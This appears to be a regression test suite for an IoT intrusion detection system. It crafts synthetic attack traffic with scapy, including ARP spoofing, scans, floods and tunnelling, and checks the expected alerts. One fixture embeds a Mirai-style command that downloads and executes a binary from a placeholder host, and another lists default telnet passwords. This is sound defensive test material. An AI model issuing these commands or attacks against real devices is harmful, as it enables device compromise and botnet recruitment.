"""
Regression tests of the IoT signatures: every scenario builds a small synthetic PCAP
(attack + background), replays it through the detectors and checks the expected alert.
A separate benign capture checks that normal IoT traffic raises nothing.

    python3 -m unittest tests.test_iot_detectors -v
"""
import asyncio
import os
import random
import string
import tempfile
import unittest
from unittest.mock import patch

from scapy.all import (ARP, BOOTP, DHCP, DNS, DNSQR, DNSRR, ICMP, IP, TCP, UDP, Ether, GRE, Raw,
                        wrpcap)

from scapy.layers.llmnr import LLMNRResponse

from tests.replay_pcap import replay
from _NetTrafic.MySnifferClass import MySniffer
from _NetTrafic.deviceInventory import DeviceInventory
from _NetTrafic.inventoryDetectors import UnknownDeviceDetector
from _NetTrafic.iotDetectors import NetworkMap

def MySnifferExtract(packet):
    return MySniffer.extract_features(packet)

IOT_DEV = "192.168.30.50"        # legitimate IoT device
ATTACKER = "192.168.30.66"       # compromised device in the IoT VLAN
ATT_MAC = "de:ad:be:ef:00:66"
IOT_MAC = "00:11:22:33:44:50"
GW = "192.168.30.1"
GW_MAC = "00:00:0c:00:00:01"
OFFICE = "192.168.20.10"
EXTERNAL = "198.51.100.10"


def eth(src_mac=ATT_MAC, dst_mac=GW_MAC):
    return Ether(src=src_mac, dst=dst_mac)


def stamp(packets, start=1_700_000_000.0, step=0.001):
    for i, p in enumerate(packets):
        if not getattr(p, "_fixed_time", False):
            p.time = start + i * step
    return packets


def background(n=50):
    """Normal IoT telemetry - mixed into every attack capture"""
    pkts = []
    for i in range(n):
        pkts.append(eth(IOT_MAC) / IP(src=IOT_DEV, dst=GW, ttl=64) /
                    TCP(sport=40000 + i % 5, dport=1883, flags="PA") / Raw(b"\x30\x10\x00\x04temp21.5C"))
    return pkts


PROFILES = {"printer": [(f"{OFFICE}/32", 445)], "hvac": []}


def known_devices(known=None, roles=None):
    """The administrator's own list must not influence the tests. known: {mac: name}, roles: {mac: role}"""
    entries = {mac: (name, None) for mac, name in (known or {}).items()}
    entries.update({mac: ("device", role) for mac, role in (roles or {}).items()})
    return patch.multiple("_NetTrafic.deviceInventory", load_devices=lambda: (entries, PROFILES), UNKNOWN_DEVICE_MODE="alert")


def run(packets, known=None, roles=None):
    with known_devices(known, roles), patch("_DB.devices.init"), tempfile.TemporaryDirectory() as tmp:
        path = os.path.join(tmp, "scenario.pcap")
        wrpcap(path, packets)
        alerts, _ = asyncio.run(replay([path], verbose=False))
    return alerts


class TestIotSignatures(unittest.TestCase):
    def setUp(self):
        devices = known_devices()
        devices.start()
        self.addCleanup(devices.stop)

    def assertAlert(self, packets, alert_type, attacker=ATTACKER):
        alerts = run(stamp(background() + packets))
        types = {a["type"] for a in alerts}
        self.assertIn(alert_type, types, f"got {types}")
        if attacker is not None:
            hits = [a for a in alerts if a["type"] == alert_type]
            self.assertIn(attacker, {a["src_ip"] for a in hits})
        return alerts

    # ---------------- Block 1: L2 / access ----------------
    def test_arp_spoof(self):
        pkts = [eth(IOT_MAC) / ARP(op=2, psrc=GW, hwsrc=GW_MAC, pdst=IOT_DEV),
                eth(ATT_MAC) / ARP(op=2, psrc=GW, hwsrc=ATT_MAC, pdst=IOT_DEV)]
        self.assertAlert(pkts, "ARP_SPOOFING_DETECTED", attacker=None)

    def test_arp_sweep(self):
        pkts = [eth(ATT_MAC, "ff:ff:ff:ff:ff:ff") / ARP(op=1, psrc=ATTACKER, hwsrc=ATT_MAC, pdst=f"192.168.30.{i}")
                for i in range(1, 60)]
        self.assertAlert(pkts, "ARP_SWEEP")

    def test_dhcp_starvation(self):
        pkts = []
        for i in range(40):
            mac = "02:00:00:%02x:%02x:%02x" % (i, i, i)
            pkts.append(Ether(src=mac, dst="ff:ff:ff:ff:ff:ff") / IP(src="0.0.0.0", dst="255.255.255.255") /
                        UDP(sport=68, dport=67) / BOOTP(chaddr=bytes.fromhex(mac.replace(":", ""))) /
                        DHCP(options=[("message-type", "discover"), "end"]))
        self.assertAlert(pkts, "DHCP_STARVATION", attacker=None)

    def test_rogue_dhcp(self):
        def offer(server, mac):
            return Ether(src=mac) / IP(src=server, dst="255.255.255.255") / UDP(sport=67, dport=68) / \
                BOOTP(op=2, chaddr=b"\x00\x11\x22\x33\x44\x50") / \
                DHCP(options=[("message-type", "offer"), ("server_id", server), "end"])
        self.assertAlert([offer(GW, GW_MAC), offer(ATTACKER, ATT_MAC)], "ROGUE_DHCP_SERVER")

    def test_mac_flood(self):
        pkts = [Ether(src="02:%02x:%02x:00:00:01" % (i // 256, i % 256), dst="ff:ff:ff:ff:ff:ff") /
                IP(src="10.0.0.1", dst="10.0.0.2") / UDP() for i in range(260)]
        self.assertAlert(pkts, "MAC_FLOOD_CAM_OVERFLOW", attacker=None)

    def test_shadow_mac_ttl(self):
        pkts = [eth(IOT_MAC) / IP(src=IOT_DEV, dst=GW, ttl=64) / TCP(dport=80, flags="S")] + \
               [eth(IOT_MAC) / IP(src=IOT_DEV, dst=GW, ttl=128) / TCP(dport=80, flags="S") for _ in range(3)]
        self.assertAlert(pkts, "DEVICE_FINGERPRINT_CHANGE", attacker=IOT_DEV)

    def test_responder_poisoning(self):
        pkts = [eth() / IP(src=ATTACKER, dst=f"192.168.30.{10+i}") / UDP(sport=5355, dport=50000) /
                LLMNRResponse(qd=DNSQR(qname=f"host{i}"), an=DNSRR(rrname=f"host{i}", rdata=ATTACKER))
                for i in range(5)]
        self.assertAlert(pkts, "NAME_RESOLUTION_POISONING")

    # ---------------- Block 2: reconnaissance / brute force ----------------
    def test_syn_scan(self):
        pkts = [eth() / IP(src=ATTACKER, dst=IOT_DEV) / TCP(sport=55555, dport=p, flags="S") for p in range(1, 100)]
        self.assertAlert(pkts, "TCP_PORT_SCAN")

    def test_udp_scan(self):
        pkts = [eth() / IP(src=ATTACKER, dst=IOT_DEV) / UDP(sport=55555, dport=p) for p in range(100, 160)]
        self.assertAlert(pkts, "UDP_PORT_SCAN")

    def test_stealth_scans(self):
        for flags, alert in (("FPU", "TCP_XMAS_SCAN"), ("", "TCP_NULL_SCAN"), ("F", "TCP_FIN_SCAN")):
            with self.subTest(alert):
                pkts = [eth() / IP(src=ATTACKER, dst=IOT_DEV) / TCP(dport=22, flags=flags)]
                self.assertAlert(pkts, alert)

    def test_mirai_scan(self):
        pkts = []
        for i in range(1, 5):
            dst = f"192.168.30.{100 + i}"
            seq = int.from_bytes(bytes(map(int, dst.split("."))), "big")
            pkts.append(eth() / IP(src=ATTACKER, dst=dst) / TCP(dport=23, flags="S", seq=seq))
        self.assertAlert(pkts, "MIRAI_SCAN_FINGERPRINT")

    def test_brute_telnet_from_iot_vlan(self):
        # Telnet brute = powtarzane proby logowania (dane klienta), nie gole SYN-y. Nowy detektor
        # liczy segmenty z danymi na :23 (jedno polaczenie bywa reuzywane), jak Mirai-loop w playbooku.
        creds = [b"root\r\n", b"admin\r\n", b"12345\r\n", b"root\r\n", b"pass\r\n", b"admin\r\n",
                 b"guest\r\n", b"1234\r\n", b"root\r\n", b"toor\r\n", b"admin\r\n", b"support\r\n"]
        pkts = [eth() / IP(src=ATTACKER, dst=IOT_DEV) / TCP(sport=41000 + i, dport=23, flags="PA") / Raw(c)
                for i, c in enumerate(creds)]
        self.assertAlert(pkts, "TELNET_BRUTE_FORCE")

    def test_brute_ssh(self):
        pkts = [eth() / IP(src=ATTACKER, dst=IOT_DEV) / TCP(sport=42000 + i, dport=22, flags="S") for i in range(15)]
        self.assertAlert(pkts, "SSH_BRUTE_FORCE")

    def test_lateral_movement(self):
        pkts = [eth() / IP(src=ATTACKER, dst=OFFICE) / TCP(dport=445, flags="S")]
        self.assertAlert(pkts, "IOT_LATERAL_MOVEMENT")

    # ---------------- Block 3: C2 / exfiltration / post-exploitation ----------------
    def test_icmp_tunnel(self):
        payload = os.urandom(400)
        pkts = [eth() / IP(src=ATTACKER, dst=EXTERNAL) / ICMP() / Raw(payload)]
        self.assertAlert(pkts, "ICMP_TUNNELING_SUSPECTED")

    def test_dns_tunnel(self):
        rnd = random.Random(1)
        pkts = []
        for _ in range(20):
            label = "".join(rnd.choice(string.ascii_lowercase + string.digits) for _ in range(50))
            pkts.append(eth() / IP(src=ATTACKER, dst=GW) / UDP(sport=53000, dport=53) /
                        DNS(rd=1, qd=DNSQR(qname=f"{label}.tunnel.twojadomena.lab", qtype="NULL")))
        self.assertAlert(pkts, "DNS_TUNNELING_SUSPECTED")

    def test_dns_water_torture(self):
        rnd = random.Random(2)
        pkts = []
        for _ in range(80):
            sub = "".join(rnd.choice(string.ascii_lowercase) for _ in range(12))
            pkts.append(eth() / IP(src=ATTACKER, dst=GW) / UDP(sport=53001, dport=53) /
                        DNS(rd=1, qd=DNSQR(qname=f"{sub}.victim.lab")))
        self.assertAlert(pkts, "DNS_WATER_TORTURE")

    def test_beacon(self):
        pkts = []
        for i in range(12):
            p = eth() / IP(src=ATTACKER, dst=EXTERNAL) / TCP(sport=50000 + i, dport=8080, flags="S")
            p.time = 1_700_000_000.0 + i * 5.0 + random.Random(i).uniform(-0.1, 0.1)
            p._fixed_time = True
            pkts.append(p)
        self.assertAlert(pkts, "C2_BEACONING")

    def test_exfil_burst(self):
        pkts = [eth() / IP(src=ATTACKER, dst=EXTERNAL) / TCP(sport=50500, dport=4444, flags="PA") / Raw(os.urandom(1400))
                for _ in range(4000)]
        self.assertAlert(pkts, "DATA_EXFILTRATION_BURST")

    def test_mirai_loader_telnet(self):
        cmd = b"cd /tmp; /bin/busybox wget http://198.51.100.10/bins/mirai.arm7; chmod 777 mirai.arm7; ./mirai.arm7\r\n"
        pkts = [eth() / IP(src=EXTERNAL, dst=IOT_DEV) / TCP(sport=51000, dport=23, flags="PA") / Raw(cmd)]
        self.assertAlert(pkts, "IOT_MALWARE_LOADER", attacker=EXTERNAL)

    def test_mirai_loader_http(self):
        req = b"GET /bins/mirai.mips HTTP/1.1\r\nHost: 198.51.100.10\r\n\r\n"
        pkts = [eth() / IP(src=IOT_DEV, dst=EXTERNAL) / TCP(sport=51001, dport=80, flags="PA") / Raw(req)]
        self.assertAlert(pkts, "IOT_MALWARE_LOADER", attacker=IOT_DEV)

    # ---------------- Block 4: DoS ----------------
    def test_syn_flood(self):
        pkts = [eth() / IP(src=ATTACKER, dst=IOT_DEV) / TCP(sport=1024 + i % 60000, dport=80, flags="S") for i in range(1100)]
        self.assertAlert(pkts, "SYN_FLOOD_FROM_SOURCE")

    def test_spoofed_syn_flood(self):
        rnd = random.Random(3)
        pkts = [eth() / IP(src=f"10.{rnd.randint(0,255)}.{rnd.randint(0,255)}.{rnd.randint(1,254)}", dst=IOT_DEV) /
                TCP(sport=1024 + i, dport=80, flags="S") for i in range(1100)]
        self.assertAlert(pkts, "SYN_FLOOD_SPOOFED", attacker=None)

    def test_udp_flood(self):
        pkts = [eth() / IP(src=ATTACKER, dst=IOT_DEV) / UDP(sport=40000, dport=53) / Raw(b"A" * 100) for _ in range(1100)]
        self.assertAlert(pkts, "UDP_FLOOD_FROM_SOURCE")

    def test_icmp_flood(self):
        pkts = [eth() / IP(src=ATTACKER, dst=IOT_DEV) / ICMP() for _ in range(1100)]
        self.assertAlert(pkts, "ICMP_FLOOD_FROM_SOURCE")

    def test_icmp_flood_from_gateway_suppressed(self):
        # Brama HSRP (.1/.2/.3) generuje duzo ICMP routujac flood - skutek ataku, nie napastnik.
        # ICMP_FLOOD_FROM_SOURCE nie powinien na nia padac (TRUSTED_ICMP_SOURCES).
        pkts = [eth() / IP(src=GW, dst=IOT_DEV) / ICMP() for _ in range(1100)]
        alerts = run(stamp(background() + pkts))
        self.assertNotIn("ICMP_FLOOD_FROM_SOURCE", {a["type"] for a in alerts})

    def test_http_flood(self):
        req = b"GET / HTTP/1.1\r\nHost: cam\r\n\r\n"
        pkts = [eth() / IP(src=ATTACKER, dst=IOT_DEV) / TCP(sport=30000 + i, dport=80, flags="PA") / Raw(req) for i in range(250)]
        self.assertAlert(pkts, "HTTP_FLOOD")

    def test_ttl1_flood(self):
        pkts = [eth() / IP(src=ATTACKER, dst=EXTERNAL, ttl=1) / TCP(dport=80, flags="S") for _ in range(250)]
        self.assertAlert(pkts, "TTL_EXPIRY_FLOOD")

    def test_overlapping_fragments(self):
        # Realistyczny teardrop/Ripple20: frag1 niesie naglowek UDP, frag2 bez proto (scapy -> 0),
        # offset 2*8=16 nachodzi na ladunek IP frag1 [0,24). Odtwarza scn_overlap_frags z playbooka.
        pkts = [eth() / IP(src=ATTACKER, dst=IOT_DEV, id=777, flags="MF", frag=0) / UDP(dport=53) / Raw(b"A" * 16),
                eth() / IP(src=ATTACKER, dst=IOT_DEV, id=777, frag=2) / Raw(b"B" * 24)]
        self.assertAlert(pkts, "IP_FRAGMENT_OVERLAP")

    def test_ip_in_ip(self):
        pkts = [eth() / IP(src=ATTACKER, dst=IOT_DEV) / IP(src="10.9.9.9", dst=IOT_DEV) / ICMP()]
        self.assertAlert(pkts, "IP_IN_IP_TUNNEL")

    def test_gre(self):
        pkts = [eth() / IP(src=ATTACKER, dst=EXTERNAL) / GRE() / IP(dst="10.1.1.1") / UDP() for _ in range(3)]
        self.assertAlert(pkts, "GRE_TUNNEL")

    # ---------------- Block 4b: volumetric / aggregate DoS ----------------
    # Aggregate windows are closed by the first packet of the next window, so every
    # scenario ends with one ordinary packet a few seconds after the attack.
    T0 = 1_700_000_000.0

    @staticmethod
    def at(packet, t):
        packet.time = t
        packet._fixed_time = True
        return packet

    def closing_packet(self, t):
        return self.at(eth(IOT_MAC) / IP(src=IOT_DEV, dst=GW) / UDP(sport=40001, dport=9999), t)

    def botnet_syn(self, n, start, step=0.001):
        rnd = random.Random(5)
        return [self.at(eth() / IP(src=f"10.{rnd.randint(0,255)}.{rnd.randint(0,255)}.{rnd.randint(1,254)}",
                                   dst=IOT_DEV) / TCP(sport=1024 + i, dport=80, flags="S"), start + i * step)
                for i in range(n)]

    def test_volumetric_spike(self):
        # 200 s of normal traffic at 10 pps, then 3 s at 1000 pps (> 20x the baseline)
        pkts = [self.at(eth(IOT_MAC) / IP(src=IOT_DEV, dst=GW) / UDP(sport=40000, dport=9999),
                        self.T0 + 1 + i * 0.1) for i in range(2000)]
        pkts += [self.at(eth() / IP(src=f"10.0.{i % 200}.{1 + i // 200}", dst=IOT_DEV) / UDP(sport=40000, dport=80),
                         self.T0 + 201 + i * 0.001) for i in range(3000)]
        pkts.append(self.closing_packet(self.T0 + 210))
        self.assertAlert(pkts, "VOLUMETRIC_DDOS_DETECTED", attacker=None)

    def test_syn_flood_asymmetry(self):
        # 600 SYNs nobody answers within one 5 s window
        pkts = self.botnet_syn(600, self.T0 + 1) + [self.closing_packet(self.T0 + 10)]
        self.assertAlert(pkts, "SYN_FLOOD_DETECTED", attacker=None)

    def test_syn_flood_high_volume(self):
        # 600 SYNs, but the server answers each one (normal SYN/ACK ratio)
        pkts = self.botnet_syn(600, self.T0 + 1)
        pkts += [self.at(eth(IOT_MAC) / IP(src=IOT_DEV, dst="10.0.0.1") / TCP(sport=80, dport=1024 + i, flags="A"),
                         self.T0 + 1.0005 + i * 0.001) for i in range(600)]
        pkts.append(self.closing_packet(self.T0 + 10))
        self.assertAlert(pkts, "SYN_FLOOD_HIGH_VOLUME", attacker=None)

    def test_distributed_ddos_below_per_source_thresholds(self):
        # Botnet: every source sends a single packet - invisible to the per-source flood
        # detector, visible only as source dispersion of the whole traffic
        pkts = self.botnet_syn(600, self.T0 + 1) + [self.closing_packet(self.T0 + 10)]
        alerts = self.assertAlert(pkts, "DISTRIBUTED_DENIAL_OF_SERVICE", attacker=None)
        self.assertNotIn("SYN_FLOOD_FROM_SOURCE", {a["type"] for a in alerts})

    # ---------------- Block 5: IoT L7 ----------------
    def test_mqtt_wildcard(self):
        subscribe = b"\x82\x06\x00\x01\x00\x01#\x00"
        pkts = [eth() / IP(src=ATTACKER, dst=IOT_DEV) / TCP(sport=45000, dport=1883, flags="PA") / Raw(subscribe)]
        self.assertAlert(pkts, "MQTT_WILDCARD_SUBSCRIBE")

    def test_mqtt_anonymous(self):
        connect = b"\x10\x12\x00\x04MQTT\x04\x02\x00\x3c\x00\x06client"
        pkts = [eth() / IP(src=ATTACKER, dst=IOT_DEV) / TCP(sport=45001, dport=1883, flags="PA") / Raw(connect)]
        self.assertAlert(pkts, "MQTT_ANONYMOUS_CONNECT")

    def test_modbus_discovery(self):
        req = b"\x00\x01\x00\x00\x00\x05\x00\x2b\x0e\x01\x00"
        pkts = [eth() / IP(src=ATTACKER, dst=IOT_DEV) / TCP(sport=45002, dport=502, flags="PA") / Raw(req)]
        self.assertAlert(pkts, "MODBUS_DEVICE_DISCOVERY")

    def test_rtsp_probe(self):
        req = b"OPTIONS rtsp://192.168.30.50/ RTSP/1.0\r\nCSeq: 1\r\n\r\n"
        pkts = [eth("00:00:0c:00:00:02") / IP(src=OFFICE, dst=IOT_DEV) / TCP(sport=45003, dport=554, flags="PA") / Raw(req)]
        self.assertAlert(pkts, "RTSP_CAMERA_PROBE", attacker=OFFICE)

    def test_ssdp_amplification(self):
        msearch = b'M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\nMAN: "ssdp:discover"\r\nST: ssdp:all\r\nMX: 1\r\n\r\n'
        pkts = [eth() / IP(src=ATTACKER, dst=IOT_DEV) / UDP(sport=1900, dport=1900) / Raw(msearch) for _ in range(60)]
        self.assertAlert(pkts, "SSDP_AMPLIFICATION_ABUSE")

    def test_coap_amplification(self):
        get = b"\x40\x01\x12\x34\xbb.well-known\x04core"
        pkts = [eth() / IP(src=ATTACKER, dst=IOT_DEV) / UDP(sport=40001, dport=5683) / Raw(get) for _ in range(60)]
        self.assertAlert(pkts, "COAP_AMPLIFICATION_ABUSE")

    # ---------------- Scanner allowlist (the NTA's own discovery) ----------------
    def test_scanner_arp_sweep_suppressed_but_spoof_still_detected(self):
        from _NetTrafic.iotDetectors import ArpDetector, NetworkMap
        from scapy.all import ARP
        net = NetworkMap()
        net.scanner_macs.add(ATT_MAC.lower())      # pretend ATTACKER is the NTA's scanner
        det = ArpDetector(net)
        # 60 ARP requests from the scanner -> no ARP_SWEEP
        alerts = []
        for i in range(1, 60):
            pkt = MySnifferExtract(eth(ATT_MAC, "ff:ff:ff:ff:ff:ff") /
                                   ARP(op=1, psrc=ATTACKER, hwsrc=ATT_MAC, pdst=f"192.168.30.{i}"))
            pkt["packet_time"] = 1_700_000_000.0 + i * 0.01
            alerts += det.process(pkt)
        self.assertNotIn("ARP_SWEEP", {a["type"] for a in alerts})
        # but an ARP spoof (op=2, changing MAC) from the same IP is STILL caught
        spoof = []
        for mac in (GW_MAC, ATT_MAC):
            pkt = MySnifferExtract(eth(mac) / ARP(op=2, psrc=GW, hwsrc=mac, pdst=IOT_DEV))
            pkt["packet_time"] = 1_700_000_100.0
            spoof += det.process(pkt)
        self.assertIn("ARP_SPOOFING_DETECTED", {a["type"] for a in spoof})

    def test_impersonation_mac_clone_with_foreign_ip(self):
        from _NetTrafic.iotDetectors import IdsImpersonationDetector, NetworkMap
        net = NetworkMap()
        net.identities.add(("192.168.30.2", ATT_MAC.lower()))   # pretend this pair is the NTA
        net.ids_ips.add("192.168.30.2"); net.ids_macs.add(ATT_MAC.lower())
        det = IdsImpersonationDetector(net)
        # attacker uses the NTA MAC but its own IP -> impersonation
        pkt = MySnifferExtract(eth(ATT_MAC) / IP(src="192.168.30.199", dst=IOT_DEV) / TCP(dport=23, flags="S"))
        pkt["packet_time"] = 1_700_000_000.0
        self.assertIn("IDS_IMPERSONATION", {a["type"] for a in det.process(pkt)})

    def test_impersonation_suppressed_sweep_still_flags_clone(self):
        # Even though the cloned MAC is on the scanner allowlist (sweep suppressed),
        # the impersonation detector still raises an alert for the clone.
        from _NetTrafic.iotDetectors import IdsImpersonationDetector, NetworkMap
        from scapy.all import ARP
        net = NetworkMap()
        net.identities.add(("192.168.30.2", ATT_MAC.lower()))
        net.ids_ips.add("192.168.30.2"); net.ids_macs.add(ATT_MAC.lower())
        net.scanner_macs.add(ATT_MAC.lower())
        imp = IdsImpersonationDetector(net)
        got = set()
        for i in range(1, 60):
            pkt = MySnifferExtract(eth(ATT_MAC, "ff:ff:ff:ff:ff:ff") /
                                   ARP(op=1, psrc="192.168.30.199", hwsrc=ATT_MAC, pdst=f"192.168.30.{i}"))
            pkt["packet_time"] = 1_700_000_000.0 + i * 0.01
            got |= {a["type"] for a in imp.process(pkt)}
        self.assertIn("IDS_IMPERSONATION", got)

    def test_real_ids_not_flagged(self):
        from _NetTrafic.iotDetectors import IdsImpersonationDetector, NetworkMap
        net = NetworkMap()
        net.identities.add(("192.168.30.2", ATT_MAC.lower()))
        net.ids_ips.add("192.168.30.2"); net.ids_macs.add(ATT_MAC.lower())
        det = IdsImpersonationDetector(net)
        pkt = MySnifferExtract(eth(ATT_MAC) / IP(src="192.168.30.2", dst=IOT_DEV) / TCP(dport=23, flags="S"))
        pkt["packet_time"] = 1_700_000_000.0
        self.assertEqual([], det.process(pkt))

    def test_scanner_port_scan_suppressed(self):
        from _NetTrafic.iotDetectors import PortScanDetector, NetworkMap
        net = NetworkMap()
        net.scanner_ips.add(ATTACKER)
        det = PortScanDetector(net)
        alerts = []
        for p in range(1, 100):
            pkt = MySnifferExtract(eth() / IP(src=ATTACKER, dst=IOT_DEV) / TCP(sport=55555, dport=p, flags="S"))
            pkt["packet_time"] = 1_700_000_000.0 + p * 0.01
            alerts += det.process(pkt)
        self.assertEqual([], alerts)

    # ---------------- Role profiles (roleProfileDetectors.py) ----------------
    @staticmethod
    def role_detector(mode="alert", roles=None):
        from _NetTrafic.iotDetectors import NetworkMap
        from _NetTrafic.roleProfileDetectors import RoleProfileDetector
        roles = {IOT_MAC.upper(): "printer", ATT_MAC: "hvac"} if roles is None else roles
        with known_devices(roles=roles):
            return RoleProfileDetector(NetworkMap(), mode=mode)

    @staticmethod
    def feed(detector, packets, step=0.01):
        alerts = []
        for i, p in enumerate(packets):
            pkt = MySnifferExtract(p)
            pkt["packet_time"] = 1_700_000_000.0 + i * step
            alerts += detector.process(pkt)
        return alerts

    @staticmethod
    def syn(dst, port, flags="S", src=IOT_DEV, mac=IOT_MAC):
        return eth(mac) / IP(src=src, dst=dst) / TCP(sport=40000, dport=port, flags=flags)

    def test_role_profile_allowed_connection(self):
        self.assertEqual([], self.feed(self.role_detector(), [self.syn(OFFICE, 445)]))

    def test_role_profile_violation(self):
        for dst, port in ((OFFICE, 8080), (EXTERNAL, 443), (EXTERNAL, 445)):
            for flags in ("S", "SEC"):                       # plain SYN and SYN with ECN bits
                alerts = self.feed(self.role_detector(), [self.syn(dst, port, flags)])
                self.assertEqual(["ROLE_PROFILE_VIOLATION"], [a["type"] for a in alerts])
                self.assertEqual((IOT_DEV, IOT_MAC, dst), (alerts[0]["src_ip"], alerts[0]["src_mac"], alerts[0]["ip"]))

    def test_role_profile_empty_allows_nothing(self):
        alerts = self.feed(self.role_detector(), [self.syn(OFFICE, 445, src=ATTACKER, mac=ATT_MAC)])
        self.assertEqual(["ROLE_PROFILE_VIOLATION"], [a["type"] for a in alerts])

    def test_role_profile_ignores_device_without_role(self):
        self.assertEqual([], self.feed(self.role_detector(roles={}), [self.syn(EXTERNAL, 443)]))
        # the same connection after routing: the frame carries the router's MAC
        self.assertEqual([], self.feed(self.role_detector(), [self.syn(EXTERNAL, 443, mac=GW_MAC)]))

    def test_role_profile_ignores_answers_and_udp(self):
        pkts = [eth(GW_MAC, IOT_MAC) / IP(src=OFFICE, dst=IOT_DEV) / TCP(sport=50000, dport=9100, flags="S"),
                eth(IOT_MAC) / IP(src=IOT_DEV, dst=OFFICE) / TCP(sport=9100, dport=50000, flags="SA"),
                eth(IOT_MAC) / IP(src=IOT_DEV, dst=OFFICE) / TCP(sport=9100, dport=50000, flags="PA") / Raw(b"ok"),
                eth(IOT_MAC) / IP(src=IOT_DEV, dst=GW) / UDP(sport=5000, dport=53) /
                DNS(rd=1, qd=DNSQR(qname="pool.ntp.org"))]
        self.assertEqual([], self.feed(self.role_detector(), pkts))

    def test_role_profile_observe_mode_only_logs(self):
        with self.assertLogs("NTA.RoleProfile", "INFO") as logs:
            detector = self.role_detector("observe")
            alerts = self.feed(detector, [self.syn(EXTERNAL, 443), self.syn(EXTERNAL, 443), self.syn(EXTERNAL, 80)])
        self.assertEqual([], alerts)
        self.assertEqual(2, sum("[observe]" in line for line in logs.output))      # one line per target and port

    def test_role_profile_limits_reports_but_never_goes_silent(self):
        scan = [self.syn(f"192.168.20.{i}", 8080) for i in range(1, 201)]
        self.assertEqual(10, len(self.feed(self.role_detector(), scan)))            # 2 s of scanning
        self.assertEqual(20, len(self.feed(self.role_detector(), scan, step=0.5)))  # 100 s = two windows

    def test_role_profile_rejects_wrong_config(self):
        with self.assertRaises(ValueError):
            self.role_detector("alarm")

    def test_role_profile_in_full_pipeline(self):
        from unittest.mock import patch
        import _NetTrafic.roleProfileDetectors as rp
        with patch.object(rp, "ROLE_PROFILE_MODE", "alert"):
            alerts = run([self.syn(EXTERNAL, 443, src=ATTACKER, mac=ATT_MAC)], roles={ATT_MAC: "hvac"})
        self.assertIn("ROLE_PROFILE_VIOLATION", [a["type"] for a in alerts])

    # ---------------- Device inventory: unknown devices, MAC -> IP ----------------
    KNOWN = {IOT_MAC: "sensor", GW_MAC: "gateway"}

    @staticmethod
    def arp(op, ip, mac, target=GW):
        return eth(mac, "ff:ff:ff:ff:ff:ff") / ARP(op=op, psrc=ip, hwsrc=mac, pdst=target)

    @staticmethod
    def dhcp_ack(ip, mac, server=GW):
        return Ether(src=GW_MAC, dst=mac) / IP(src=server, dst=ip) / UDP(sport=67, dport=68) / \
            BOOTP(op=2, yiaddr=ip, chaddr=bytes.fromhex(mac.replace(":", ""))) / \
            DHCP(options=[("message-type", "ack"), ("server_id", server), "end"])

    def unknown_alerts(self, packets, known=None, step=0.001):
        alerts = run(stamp(packets, step=step), self.KNOWN if known is None else known)
        return [a for a in alerts if a["type"] == "UNKNOWN_DEVICE"]

    def test_unknown_device_is_reported_once(self):
        hits = self.unknown_alerts([self.arp(1, ATTACKER, ATT_MAC) for _ in range(100)], step=1)
        self.assertEqual([(ATTACKER, ATT_MAC)], [(a["src_ip"], a["src_mac"]) for a in hits])

    def test_unknown_device_reported_again_with_new_ip(self):
        hits = self.unknown_alerts([self.arp(1, ATTACKER, ATT_MAC), self.arp(1, "192.168.30.77", ATT_MAC)])
        self.assertEqual([ATTACKER, "192.168.30.77"], [a["src_ip"] for a in hits])

    def test_unknown_device_from_dhcp(self):
        self.assertEqual([ATTACKER], [a["src_ip"] for a in self.unknown_alerts([self.dhcp_ack(ATTACKER, ATT_MAC)])])

    def test_unknown_device_using_somebody_elses_ip(self):
        hits = self.unknown_alerts([self.arp(1, IOT_DEV, IOT_MAC), self.arp(1, IOT_DEV, ATT_MAC)])
        self.assertEqual([("0.0.0.0", ATT_MAC, IOT_DEV)], [(a["src_ip"], a["src_mac"], a["ip"]) for a in hits])

    def test_known_devices_are_quiet(self):
        pkts = [self.arp(1, IOT_DEV, IOT_MAC), self.arp(2, GW, GW_MAC, IOT_DEV), self.arp(1, "0.0.0.0", ATT_MAC)]
        self.assertEqual([], self.unknown_alerts(pkts))
        self.assertEqual([], self.unknown_alerts(pkts, known={IOT_MAC.upper().replace(":", "-"): "s", GW_MAC: "g"}))

    def test_empty_known_list_only_logs(self):
        with self.assertLogs("NTA.Inventory", "INFO") as logs:
            self.assertEqual([], self.unknown_alerts([self.arp(1, ATTACKER, ATT_MAC)], known={}))
        self.assertTrue(any(f"add {ATT_MAC}" in line for line in logs.output))

    def test_unknown_device_flood_is_limited(self):
        pkts = [self.arp(1, f"192.168.30.{i}", "02:00:00:00:00:%02x" % i) for i in range(10, 110)]
        self.assertEqual(10, len(self.unknown_alerts(pkts)))

    def test_unknown_device_ignores_warmup(self):
        from _Alerts.AlertManager import AlertManager
        with known_devices(self.KNOWN):
            alert, = UnknownDeviceDetector(NetworkMap()).observe(ATTACKER, ATT_MAC, 1000.0)
        manager = AlertManager(warmup_sec=60, store=False, log_alerts=False)
        self.assertTrue(manager.accept(alert))
        self.assertFalse(manager.accept({"type": "OTHER", "src_ip": ATTACKER, "ip": GW}))

    def test_arp_spoof_names_the_attackers_own_ip(self):
        for known in ({}, self.KNOWN):
            with self.subTest(known=bool(known)):
                pkts = [self.arp(2, GW, GW_MAC, IOT_DEV), self.arp(1, ATTACKER, ATT_MAC)]
                for _ in range(5):                      # the real gateway keeps answering in between
                    pkts += [self.arp(2, GW, ATT_MAC, IOT_DEV), self.arp(2, GW, GW_MAC, IOT_DEV)]
                hits = [a for a in run(stamp(pkts, step=40), known) if a["type"] == "ARP_SPOOFING_DETECTED"]
                self.assertEqual({(ATTACKER, ATT_MAC, GW)}, {(a["src_ip"], a["src_mac"], a["ip"]) for a in hits})

    def test_arp_spoof_started_before_nta(self):
        # Without the known list the first MAC would win; the known gateway takes its address back
        pkts = [self.arp(1, ATTACKER, ATT_MAC), self.arp(2, GW, ATT_MAC, IOT_DEV),
                self.arp(2, GW, GW_MAC, IOT_DEV), self.arp(2, GW, ATT_MAC, IOT_DEV)]
        hits = [a for a in run(stamp(pkts), self.KNOWN) if a["type"] == "ARP_SPOOFING_DETECTED"]
        self.assertEqual({(ATTACKER, ATT_MAC)}, {(a["src_ip"], a["src_mac"]) for a in hits})

    def test_spoofed_flood_names_the_attackers_own_ip(self):
        pkts = [self.arp(1, ATTACKER, ATT_MAC)]
        pkts += [eth() / IP(src=f"10.1.{i // 250}.{i % 250 + 1}", dst=IOT_DEV) / TCP(dport=80, flags="S")
                 for i in range(1100)]
        self.assertAlert(pkts, "SYN_FLOOD_SPOOFED")

    def test_inventory_address_ownership(self):
        inv = DeviceInventory({})
